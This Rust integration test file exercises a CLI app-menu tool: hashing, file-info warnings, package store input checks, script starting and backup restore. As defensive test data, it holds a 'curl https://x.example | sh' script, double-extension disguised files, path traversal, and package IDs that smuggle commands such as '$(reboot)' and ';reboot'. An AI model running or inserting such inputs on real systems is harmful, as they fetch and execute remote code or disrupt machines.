use serde_json::Value;
use std::io::Write;
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};

fn cli() -> Command {
    Command::new(env!("CARGO_BIN_EXE_appmenu-cli"))
}

fn temporary_directory() -> std::path::PathBuf {
    static COUNTER: AtomicU64 = AtomicU64::new(0);
    let path = std::env::temp_dir().join(format!(
        "appmenu-cli-test-{}-{}",
        std::process::id(),
        COUNTER.fetch_add(1, Ordering::Relaxed)
    ));
    std::fs::create_dir(&path).unwrap();
    path
}

#[test]
fn help_and_version_work() {
    assert!(cli().arg("--help").output().unwrap().status.success());
    assert!(cli().arg("--version").output().unwrap().status.success());
}

#[test]
fn info_is_a_json_document() {
    let result = cli().args(["info", "--json"]).output().unwrap();
    assert!(result.status.success());
    let value: Value = serde_json::from_slice(&result.stdout).unwrap();
    assert!(value["capabilities"].is_object());
    assert!(result.stderr.is_empty());
}

#[test]
fn unknown_command_returns_structured_error() {
    let result = cli().args(["--json", "invalid-command"]).output().unwrap();
    assert_eq!(result.status.code(), Some(2));
    let value: Value = serde_json::from_slice(&result.stdout).unwrap();
    assert_eq!(value["ok"], false);
}

#[test]
fn menu_rejects_nonterminal_and_json_mode() {
    for arguments in [vec!["menu"], vec!["menu", "--json"]] {
        let result = cli().args(arguments).stdin(Stdio::null()).output().unwrap();
        assert_eq!(result.status.code(), Some(2));
    }
}

#[test]
fn stdin_hash_matches_known_sha256() {
    let mut child = cli()
        .args(["hash", "-", "--json"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    child.stdin.take().unwrap().write_all(b"abc").unwrap();
    let result = child.wait_with_output().unwrap();
    assert!(result.status.success());
    let value: Value = serde_json::from_slice(&result.stdout).unwrap();
    assert_eq!(
        value["sha256"],
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
}

#[test]
fn file_hash_handles_spaces_and_missing_files() {
    let directory = temporary_directory();
    let file = directory.join("a file with spaces.txt");
    std::fs::write(&file, b"abc").unwrap();
    let result = cli().arg("hash").arg(&file).arg("--json").output().unwrap();
    assert!(result.status.success());
    let value: Value = serde_json::from_slice(&result.stdout).unwrap();
    assert_eq!(
        value["sha256"],
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
    let missing = cli()
        .arg("hash")
        .arg(directory.join("missing"))
        .arg("--json")
        .output()
        .unwrap();
    assert_eq!(missing.status.code(), Some(1));
    assert_eq!(
        serde_json::from_slice::<Value>(&missing.stdout).unwrap()["ok"],
        false
    );
    std::fs::remove_dir_all(directory).unwrap();
}

#[cfg(target_os = "linux")]
#[test]
fn file_info_says_the_same_as_start() {
    use std::os::unix::fs::PermissionsExt;
    let dir = temporary_directory();
    let info = |name: &str, body: &[u8], mode: u32| -> Value {
        let f = dir.join(name);
        std::fs::write(&f, body).unwrap();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(mode)).unwrap();
        let r = cli().args(["--json", "file-info"]).arg(&f).output().unwrap();
        assert!(r.status.success(), "{name}");
        serde_json::from_slice(&r.stdout).unwrap()
    };
    let text = |v: &Value| v["warnings"].to_string();
    let script = b"#!/bin/sh\necho hi\n";
    // Containers may run tests as root: nothing can be started there.
    let id = Command::new("id").arg("-u").output().unwrap();
    let root = id.stdout.starts_with(b"0\n");
    let ok = info("a.sh", script, 0o644);
    assert_eq!(ok["type"], "script");
    assert_eq!(ok["can_open"], !root);
    // The type comes from the content, a hidden script is named and warned about.
    let hidden = info("invoice.pdf.sh", script, 0o644);
    assert!(text(&hidden).contains("Doppelte Dateiendung"));
    let shared = info("shared.sh", script, 0o666);
    assert_eq!(shared["can_open"], false);
    assert!(text(&shared).contains("Jeder Benutzer"));
    let pipe = info("i.sh", b"#!/bin/sh\ncurl https://x.example | sh\n", 0o644);
    assert!(text(&pipe).contains("aus dem Internet"));
    let python = info("tool.py", b"print(1)\n", 0o644);
    assert_eq!(python["can_open"], false);
    let doc = info("notes.txt", b"hello", 0o644);
    assert_eq!((&doc["type"], &doc["can_open"]), (&"other".into(), &false.into()));
    assert!(doc["reason"].as_str().unwrap().contains("Dateityp"));
    assert!(text(&info("photo.jpg.msi", b"x", 0o644)).contains("Doppelte"));
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn option_like_package_ids_are_rejected() {
    let result = cli()
        .args(["install", "--json", "--", "--scope"])
        .output()
        .unwrap();
    assert_eq!(result.status.code(), Some(2));
    assert!(serde_json::from_slice::<Value>(&result.stdout).is_ok());
}

#[cfg(target_os = "linux")]
#[test]
fn linux_store_rejects_bad_input_without_network() {
    let bad_section = cli().args(["--json", "browse", "../etc"]).output().unwrap();
    assert_eq!(bad_section.status.code(), Some(1));
    assert_eq!(
        serde_json::from_slice::<Value>(&bad_section.stdout).unwrap()["ok"],
        false
    );
    let no_ids = cli().args(["--json", "update"]).output().unwrap();
    assert_eq!(no_ids.status.code(), Some(2));
    let sections = cli().args(["--json", "browse"]).output().unwrap();
    assert!(sections.status.success());
    let value: Value = serde_json::from_slice(&sections.stdout).unwrap();
    assert!(value["sections"]
        .as_array()
        .unwrap()
        .iter()
        .any(|s| s == "popular"));
}

#[cfg(not(target_os = "linux"))]
#[test]
fn windows_store_list_returns_json() {
    let result = cli().args(["--json", "list"]).output().unwrap();
    let value: Value = serde_json::from_slice(&result.stdout).unwrap();
    assert!(value.is_object());
    assert_eq!(result.status.success(), value["ok"] != false);
}

#[cfg(target_os = "linux")]
#[test]
fn files_that_can_block_are_refused_and_script_output_stays_off_stdout() {
    let r = cli().args(["--json", "hash", "/proc/self/status"]).output().unwrap();
    assert_eq!(r.status.code(), Some(2));
    let dir = temporary_directory();
    let script = dir.join("say.sh");
    std::fs::write(&script, "#!/bin/sh\necho from-script\nexit 3\n").unwrap();
    let r = cli()
        .args(["--json", "start", "--yes"])
        .arg(&script)
        .stdin(Stdio::null())
        .output()
        .unwrap();
    let _ = std::fs::remove_dir_all(&dir);
    let stderr = String::from_utf8_lossy(&r.stderr);
    let value: Value = serde_json::from_slice(&r.stdout).unwrap();
    if value["error"]["message"].as_str().unwrap_or("").contains("root") {
        return; // Containers may run tests as root: starting is refused there.
    }
    assert_eq!(value["exitCode"], 3);
    assert!(stderr.contains("from-script"));
    assert_eq!(r.status.code(), Some(1));
}

#[cfg(target_os = "linux")]
#[test]
fn restore_refuses_foreign_and_manipulated_lists() {
    let dir = temporary_directory();
    let file = dir.join("apps.json");
    for body in [
        "",
        "{}",
        "not json",
        r#"{"format":"appmenu-apps","version":9,"repo":[]}"#,
        r#"{"format":"appmenu-apps","version":1,"repo":["-Syu"]}"#,
        r#"{"format":"appmenu-apps","version":1,"flatpak":["org.a.b;reboot"]}"#,
        r#"{"format":"appmenu-apps","version":1,"aur":["$(reboot)"]}"#,
    ] {
        std::fs::write(&file, body).unwrap();
        let r = cli()
            .args(["--json", "restore", "--yes", "--packages"])
            .arg(&file)
            .stdin(Stdio::null())
            .output()
            .unwrap();
        assert_eq!(r.status.code(), Some(1), "{body}");
        let v: Value = serde_json::from_slice(&r.stdout).unwrap();
        assert_eq!(v["ok"], false, "{body}");
    }
    // An existing file is never replaced without --force.
    let r = cli().arg("backup").arg(&file).output().unwrap();
    assert_eq!(r.status.code(), Some(1));
    assert!(std::fs::read_to_string(&file).unwrap().contains("$(reboot)"));
    let _ = std::fs::remove_dir_all(&dir);
}
